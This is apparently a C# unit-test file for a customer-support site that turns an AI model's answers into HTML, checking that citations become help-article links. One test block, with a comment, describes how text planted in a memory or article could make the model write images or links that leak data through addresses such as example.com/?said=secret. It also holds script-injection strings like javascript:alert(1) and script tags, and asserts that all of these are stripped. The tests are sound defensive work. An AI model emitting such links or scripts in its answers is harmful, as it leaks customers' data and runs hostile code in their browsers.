using CustomerSupport.Web;

namespace CustomerSupport.Tests;

/// <summary>How an answer of the model becomes part of the page.</summary>
public sealed class AnswerTests
{
    // gpt-oss writes its citations in lenticular brackets whatever the instructions say.
    [Theory]
    [InlineData("Covered [Wheel warranty].")]
    [InlineData("Covered 【wheel warranty】.")]
    public void ACitedTitleLinksToItsArticle(string answer) =>
        Assert.Equal("""<p>Covered <a href="/help/wheel-warranty">Wheel warranty</a>.</p>""", Html(answer));

    [Theory]
    [InlineData("Covered [Wheel warranty: What is covered].")]
    [InlineData("Covered 【wheel warranty: what is covered】.")]
    public void ACitedSectionLinksToItsPlaceInTheArticle(string answer) => Assert.Equal(
        """<p>Covered <a href="/help/wheel-warranty#what-is-covered">Wheel warranty: What is covered</a>.</p>""", Html(answer));

    [Theory]
    [InlineData("- Covered 【Wheel warranty】", """<a href="/help/wheel-warranty">Wheel warranty</a>""")]
    [InlineData("**Covered** by the **[Wheel warranty]**", """<strong><a href="/help/wheel-warranty">Wheel warranty</a></strong>""")]
    [InlineData("See [Refunds] and [Shipping times]", """<a href="/help/refunds">Refunds</a> and <a href="/help/shipping">Shipping times</a>""")]
    public void CitationsWorkInsideMarkdown(string answer, string expected) => Assert.Contains(expected, Html(answer), StringComparison.Ordinal);

    [Fact]
    public void WhatIsNotAnArticleStaysText() => Assert.Equal("<p>Not an article: [your order] 【1】</p>", Html("Not an article: [your order] 【1】"));

    [Fact]
    public void MarkdownIsRendered()
    {
        string html = Html("Order **SW-1002**:\n\n- wheels\n- *spokes*\n\n| Part | Price |\n| --- | --- |\n| Chain | 34.50 |");

        Assert.Contains("<strong>SW-1002</strong>", html, StringComparison.Ordinal);
        Assert.Contains("<li><em>spokes</em></li>", html, StringComparison.Ordinal);
        Assert.Contains("<td>34.50</td>", html, StringComparison.Ordinal);
    }

    [Fact]
    public void ALineBreakStaysOne() => Assert.Contains("one<br", Html("one\ntwo"), StringComparison.Ordinal);

    // A text planted in a memory or an article could make the model write one of these. An image would send what is in its
    // address to someone else as soon as it is shown, and a link when it is clicked.
    [Theory]
    [InlineData("![bike](https://example.com/?said=secret)", "bike")]
    [InlineData("[bike](https://example.com/?said=secret)", "bike")]
    [InlineData("[**my** bike](https://example.com/?said=secret)", "bike")]
    [InlineData("[bike](//example.com/?said=secret)", "bike")]
    [InlineData("[bike](/help/../refunds)", "bike")]
    [InlineData("[bike](/help/refunds#elsewhere)", "bike")]
    [InlineData("[bike](javascript:alert(1))", "bike")]
    [InlineData("[bike][1]\n\n[1]: https://example.com/?said=secret", "bike")]
    [InlineData("![bike][1]\n\n[1]: https://example.com/?said=secret", "bike")]
    [InlineData("[![bike](https://example.com/a)](https://example.com/b)", "bike")]
    [InlineData("<https://example.com/?said=secret>", "example.com")]
    [InlineData("<img src=\"https://example.com/?said=secret\"> bike", "bike")]
    [InlineData("<div>\n<script>alert(1)</script>\n</div>\n\nbike", "bike")]
    public void NothingFromElsewhereIsLoadedOrLinked(string answer, string text)
    {
        string html = Html(answer);

        Assert.Contains(text, html, StringComparison.Ordinal);
        Assert.DoesNotContain("<a ", html, StringComparison.Ordinal);
        Assert.DoesNotContain("<img", html, StringComparison.Ordinal);
        Assert.DoesNotContain("<script", html, StringComparison.Ordinal);
    }

    [Fact]
    public void AnUnfinishedAnswerIsShownAsFarAsItGot() => Assert.Contains("Covered by **the [Wheel", Html("Covered by **the [Wheel"), StringComparison.Ordinal);

    // Markdig gives up on these. The page renders this inside a component, where an exception ends the customer's session.
    [Theory]
    [InlineData(">", 200)]
    [InlineData("[", 500)]
    [InlineData("- ", 500)]
    public void AnAnswerThatIsNestedTooDeeplyIsShownAsText(string nesting, int times)
    {
        string html = Html(string.Concat(Enumerable.Repeat(nesting, times)) + " <script>alert(1)</script>\nbike");

        Assert.Contains("bike", html, StringComparison.Ordinal);
        Assert.Contains("<br", html, StringComparison.Ordinal);
        Assert.DoesNotContain("<script", html, StringComparison.Ordinal);
    }

    private static string Html(string answer) => Answer.ToHtml(answer).Trim();
}
